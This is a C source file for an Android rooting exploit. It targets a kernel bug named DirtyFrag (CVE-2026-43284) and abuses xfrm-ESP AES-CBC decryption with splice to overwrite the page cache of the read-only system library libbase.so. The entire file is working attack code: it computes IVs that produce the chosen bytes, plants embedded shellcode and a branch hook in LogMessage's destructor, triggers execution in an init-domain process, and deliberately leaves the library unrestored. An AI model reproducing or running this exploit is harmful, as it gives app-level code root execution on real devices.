// SPDX-License-Identifier: GPL-2.0-only
// Adapted from DFRoot (diabl0w/DFRoot, GPL-2.0) and DirtyWrap-Android/DWRoot (GPL-2.0). See THIRD_PARTY_NOTICES.md.
// DirtyFrag (CVE-2026-43284): xfrm-ESP AES-CBC page-cache write, libbase
// LogMessage hook, and init-domain shellcode trigger.
//
// Runs as the app uid via nativeLibraryDir. Args are produced by the Java layer
// from IpSecManager (same handshake as DFRoot).
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <unistd.h>
#include "aes256.h"

#define BLOB_CODE_OFF    0x0    /* entry - blob base */
#define BLOB_FIRST_INSN  0x0c   /* main.S first_inst_copy offset */
#define MAX_SHELLCODE_SIZE 4096u
#define MAX_PATCH_LEN    2048u

static int      g_encap_port;
static int      g_sender_port;
static uint32_t g_spi;
static uint32_t g_seq = 1;
static uint8_t  g_aes_key[32];
static char     g_lock_tag[16];
static char     g_lock_path[32];

asm(
    ".section .data\n"
    ".global dw_blob_start\n.global dw_blob_end\n"
    "dw_blob_start:\n.incbin \"sc_blob.bin\"\n"
    "dw_blob_end:\n"
);
extern uint8_t dw_blob_start[], dw_blob_end[];

struct PatchRestore {
    const char *lib;
    uint64_t    tramp_aligned;
    uint8_t     tramp_orig[16];
    uint64_t    shell_off;
    uint32_t    shell_len;
    uint8_t     shell_orig[MAX_PATCH_LEN];
    int         valid;
};
static struct PatchRestore g_r;

struct hook_plan {
    const char *lib;
    const char *sym;
    uint64_t hook_off;
    uint64_t shell_off;
    uint32_t first_insn;
    uint32_t hook_insn;
    uint32_t jmpback;
    size_t stage_len;
    size_t padded;
    uint64_t tramp_aligned;
    uint32_t tramp_pos;
};

int find_hook_target(const char *lib, const char *sym,
                     uint64_t *hook, uint64_t *payload, uint32_t *first_insn,
                     size_t shellcode_size);

static int hex_to_bytes(const char *hex, uint8_t *out, size_t len)
{
    if (strlen(hex) != len * 2) return -1;
    for (size_t i = 0; i < len; i++) {
        unsigned int b;
        if (sscanf(hex + i * 2, "%2x", &b) != 1) return -1;
        out[i] = (uint8_t)b;
    }
    return 0;
}

static int setup(int argc, char **argv)
{
    int encap = 0, sender = 0, have_aes = 0;
    uint32_t spi = 0;
    const char *lock = NULL;
    for (int i = 1; i < argc; i++) {
        const char *a = argv[i];
        if (!strcmp(a, "--encap-port") && i + 1 < argc) encap = atoi(argv[++i]);
        else if (!strcmp(a, "--sender-port") && i + 1 < argc) sender = atoi(argv[++i]);
        else if (!strcmp(a, "--spi") && i + 1 < argc) spi = (uint32_t)strtoul(argv[++i], NULL, 0);
        else if (!strcmp(a, "--aes-key") && i + 1 < argc) have_aes = hex_to_bytes(argv[++i], g_aes_key, 32) == 0;
        else if (!strcmp(a, "--lock") && i + 1 < argc) lock = argv[++i];
        else { printf("bad arg %s\n", a); return 2; }
    }
    if (!encap || !sender || !spi || !have_aes || !lock) {
        printf("usage: --encap-port N --sender-port N --spi N --aes-key HEX --lock STR\n");
        return 2;
    }
    snprintf(g_lock_tag, sizeof(g_lock_tag), "%s", lock);
    snprintf(g_lock_path, sizeof(g_lock_path), "/dev/.dwfrag.%s", lock);
    g_encap_port = encap; g_sender_port = sender; g_spi = spi; g_seq = 1;
    printf("=== setup ===\n");
    printf("encap port: %d sender port: %d spi: 0x%x lock: %s\n", encap, sender, spi, g_lock_path);
    return 0;
}

/* IV = AES256_ECB_DEC(key, old_content) XOR desired
 * kernel CBC-decrypt: pt = AES_DEC(key, ct) XOR IV = AES_DEC(key, old) XOR IV = desired */
static void compute_iv(const uint8_t old_content[16], const uint8_t desired[16], uint8_t iv[16])
{
    uint8_t dec[16];
    aes256_ecb_decrypt(g_aes_key, old_content, dec);
    for (int i = 0; i < 16; i++)
        iv[i] = dec[i] ^ desired[i];
}

/* Patch len bytes (multiple of 16) into file page cache at foff via ESP AES-CBC. */
static int patch_file_cbc(const char *path, const uint8_t *payload, size_t len, size_t foff)
{
    if (len == 0 || len % 16 != 0) {
        printf("patch_file_cbc: bad len %zu\n", len);
        return -1;
    }
    int sk = socket(AF_INET, SOCK_DGRAM, 0);
    if (sk < 0) { printf("socket: %s\n", strerror(errno)); return -1; }
    int opt = 1;
    setsockopt(sk, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));
    struct sockaddr_in src = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)g_sender_port),
        .sin_addr   = { .s_addr = htonl(INADDR_LOOPBACK) },
    };
    if (bind(sk, (struct sockaddr *)&src, sizeof(src)) < 0)
        printf("bind sender port %d: %s\n", g_sender_port, strerror(errno));
    struct sockaddr_in dst = {
        .sin_family = AF_INET,
        .sin_port   = htons((uint16_t)g_encap_port),
        .sin_addr   = { .s_addr = htonl(INADDR_LOOPBACK) },
    };
    if (connect(sk, (struct sockaddr *)&dst, sizeof(dst)) < 0) {
        printf("connect encap port %d: %s\n", g_encap_port, strerror(errno));
        close(sk);
        return -1;
    }
    int file_fd = open(path, O_RDONLY);
    if (file_fd < 0) { printf("open %s: %s\n", path, strerror(errno)); close(sk); return -1; }
    int pfd[2];
    if (pipe(pfd) < 0) { printf("pipe: %s\n", strerror(errno)); close(file_fd); close(sk); return -1; }

    int rc = 0;
    size_t blocks = len / 16;
    for (size_t i = 0; i < blocks; i++) {
        off_t off = (off_t)(foff + i * 16);
        int ok = 0;
        for (int attempt = 0; attempt < 4 && !ok; attempt++) {
            uint8_t oldc[16] = {0};
            if (pread(file_fd, oldc, 16, off) != 16) {
                printf("pread 0x%lx: %s\n", (long)off, strerror(errno));
                rc = -1;
                goto out;
            }
            uint8_t desired[16];
            memcpy(desired, payload + i * 16, 16);
            if (memcmp(oldc, desired, 16) == 0) { ok = 1; break; }
            uint8_t iv[16];
            compute_iv(oldc, desired, iv);

            uint8_t hdr[24];
            uint32_t spi_be = htonl(g_spi), seq_be = htonl(g_seq++);
            memcpy(hdr + 0, &spi_be, 4);
            memcpy(hdr + 4, &seq_be, 4);
            memcpy(hdr + 8, iv, 16);

            struct iovec iov = { .iov_base = hdr, .iov_len = 24 };
            if (vmsplice(pfd[1], &iov, 1, SPLICE_F_GIFT) != 24) {
                printf("vmsplice hdr: %s\n", strerror(errno));
                continue;
            }
            off_t foff2 = off;
            if (splice(file_fd, &foff2, pfd[1], NULL, 16, SPLICE_F_MOVE) != 16) {
                printf("splice file: %s\n", strerror(errno));
                continue;
            }
            ssize_t s = splice(pfd[0], NULL, sk, NULL, 40, 0);
            if (s != 40) {
                printf("splice pipe->udp: %zd/40 errno=%s\n", s, strerror(errno));
                continue;
            }
            uint8_t chk[16];
            if (pread(file_fd, chk, 16, off) == 16 && memcmp(chk, desired, 16) == 0)
                ok = 1;
            else
                printf("block 0x%lx verify miss (attempt %d)\n", (long)off, attempt + 1);
        }
        if (!ok) {
            printf("patch failed at 0x%lx (block %zu/%zu)\n", (long)off, i, blocks);
            rc = -1;
            goto out;
        }
    }
    printf("patched %zu bytes to %s+0x%zx\n", len, path, foff);
out:
    close(pfd[0]); close(pfd[1]); close(file_fd); close(sk);
    return rc;
}

static int plan_hook(const char *lib, const char *sym, size_t stage_len,
                     struct hook_plan *plan)
{
    const uint32_t BRANCH = 0x14000000;
    if (!lib || !sym || !plan) return -1;
    if (stage_len < 16 || stage_len > MAX_SHELLCODE_SIZE) {
        printf("unexpected blob len %u\n", (unsigned int)stage_len);
        return -1;
    }
    size_t padded = ((size_t)stage_len + 15u) & ~(size_t)15u;
    if (padded > MAX_PATCH_LEN) return -1;

    memset(plan, 0, sizeof(*plan));
    plan->lib = lib;
    plan->sym = sym;
    plan->stage_len = stage_len;
    plan->padded = padded;

    printf("Finding symbol offsets for %s:\n", lib);
    int fr = find_hook_target(lib, sym, &plan->hook_off, &plan->shell_off,
                              &plan->first_insn, padded);
    if (fr) {
        printf("find_hook_target failed (%d) for %s\n", fr, lib);
        return fr;
    }
    /* A previous DirtyFrag run already replaced the first instruction at the
     * hook site with a branch. Restore the known original first instruction of
     * libbase _ZN7android4base10LogMessageD1Ev (sub sp, sp, #0x70) so the new
     * shellcode executes it before returning to hook+4. */
    if (strcmp(lib, "/system/lib64/libbase.so") == 0 &&
        strcmp(sym, "_ZN7android4base10LogMessageD1Ev") == 0) {
        plan->first_insn = 0xd101c3ffu;
    }
    printf("Found: hook=0x%lx shellcode=0x%lx len=%zu\n",
           (unsigned long)plan->hook_off, (unsigned long)plan->shell_off, padded);

    plan->hook_insn =
            BRANCH | (uint32_t)((((int64_t)plan->shell_off + BLOB_CODE_OFF -
                                  (int64_t)plan->hook_off) >> 2) & 0x3ffffff);
    if (plan->first_insn == plan->hook_insn) {
        printf("%s hook site already branches to our shellcode; refusing\n", lib);
        return -1;
    }
    plan->jmpback =
            BRANCH | (uint32_t)(((((int64_t)plan->hook_off + 4) -
                                  ((int64_t)plan->shell_off + stage_len - 4)) >> 2) &
                                0x3ffffff);
    plan->tramp_aligned = plan->hook_off & ~(uint64_t)15;
    plan->tramp_pos = (uint32_t)(plan->hook_off & 15);
    if (plan->tramp_pos + 4 > 16) return -1;
    return 0;
}

static int patch_lock_tag(uint8_t *buf, size_t len)
{
    static const char prefix[] = "/dev/.dwfrag.";
    const size_t plen = sizeof(prefix) - 1;
    for (size_t i = 0; i + plen + 8 <= len; i++) {
        if (memcmp(buf + i, prefix, plen) == 0) {
            memcpy(buf + i + plen, g_lock_tag, 8);
            return 0;
        }
    }
    return -1;
}

static uint8_t *build_payload(const struct hook_plan *plan, size_t *out_len)
{
    if (!plan || !out_len) return NULL;
    if (plan->padded > MAX_PATCH_LEN || plan->stage_len < BLOB_FIRST_INSN + 4)
        return NULL;
    uint8_t *buf = calloc(1, plan->padded);
    if (!buf) return NULL;
    memcpy(buf, dw_blob_start, plan->stage_len);
    if (patch_lock_tag(buf, plan->stage_len) != 0) {
        printf("lock tag placeholder not found in shellcode blob\n");
        free(buf);
        return NULL;
    }
    memcpy(&buf[plan->stage_len - 4], &plan->jmpback, 4);
    memcpy(&buf[BLOB_FIRST_INSN], &plan->first_insn, 4);
    *out_len = plan->padded;
    return buf;
}

static int patch_hook(const char *lib, const char *sym)
{
    size_t stage_len = (size_t)(dw_blob_end - dw_blob_start);
    struct hook_plan plan;
    int rc = plan_hook(lib, sym, stage_len, &plan);
    if (rc) return rc;

    size_t payload_len = 0;
    uint8_t *payload = build_payload(&plan, &payload_len);
    if (!payload) return -1;

    memset(&g_r, 0, sizeof(g_r));
    g_r.lib = plan.lib;
    g_r.tramp_aligned = plan.tramp_aligned;
    g_r.shell_off = plan.shell_off;
    g_r.shell_len = (uint32_t)plan.padded;
    int fd = open(plan.lib, O_RDONLY);
    if (fd < 0) {
        printf("open %s: %s\n", plan.lib, strerror(errno));
        free(payload);
        return -1;
    }
    ssize_t sn = pread(fd, g_r.shell_orig, plan.padded, (off_t)plan.shell_off);
    ssize_t tn = pread(fd, g_r.tramp_orig, 16, (off_t)plan.tramp_aligned);
    close(fd);
    if (sn != (ssize_t)plan.padded || tn != 16) {
        printf("pread save failed shell=%zd/%zu tramp=%zd/16\n", sn, plan.padded, tn);
        free(payload);
        return -1;
    }
    g_r.valid = 1;

    printf("patch: %s <- shellcode (%zu bytes @ 0x%lx)\n",
           plan.lib, payload_len, (long)plan.shell_off);
    rc = patch_file_cbc(plan.lib, payload, payload_len, (size_t)plan.shell_off);
    free(payload);
    if (rc) {
        printf("shellcode patch failed\n");
        return rc;
    }

    uint8_t blk[16];
    memcpy(blk, g_r.tramp_orig, 16);
    memcpy(&blk[plan.tramp_pos], &plan.hook_insn, 4);
    printf("patch: %s <- trampoline (16 bytes @ 0x%llx, word +%u)\n",
           plan.lib, (unsigned long long)plan.tramp_aligned, plan.tramp_pos);
    rc = patch_file_cbc(plan.lib, blk, 16, (size_t)plan.tramp_aligned);
    if (rc) printf("trampoline patch failed\n");
    return rc;
}

static int createOrphanProcess(void)
{
    printf("Triggering hook...\n");
    int pid = fork();
    if (pid < 0) { printf("fork: %s\n", strerror(errno)); return -1; }
    if (pid == 0) {
        int pid2 = fork();
        if (pid2 == 0) { sleep(1); _exit(0); }
        _exit(0);
    }
    TEMP_FAILURE_RETRY(waitpid(pid, NULL, 0));
    return 0;
}

static int exploit(void)
{
    printf("=== exploit ===\n");
    int rc = patch_hook("/system/lib64/libbase.so",
                        "_ZN7android4base10LogMessageD1Ev");
    if (rc) {
        printf("hook patch failed rc=%d\n", rc);
        return 3;
    }

    usleep(300 * 1000);
    createOrphanProcess();

    int fired = 0;
    for (int i = 0; i < 600; i++) {
        usleep(10000);
        if (access(g_lock_path, F_OK) == 0) { fired = 1; break; }
    }
    printf(fired ? "HOOK_FIRED lock=%s\n" : "TIMEOUT waiting for %s\n", g_lock_path);
    usleep(1000 * 1000);
    /* shellcode child stays resident in the hooked page: DO NOT restore libbase */
    return fired ? 0 : 4;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);
    int s = setup(argc, argv);
    if (s != 0) return s;
    int rc = exploit();
    printf("EXIT %d\n", rc);
    return rc;
}
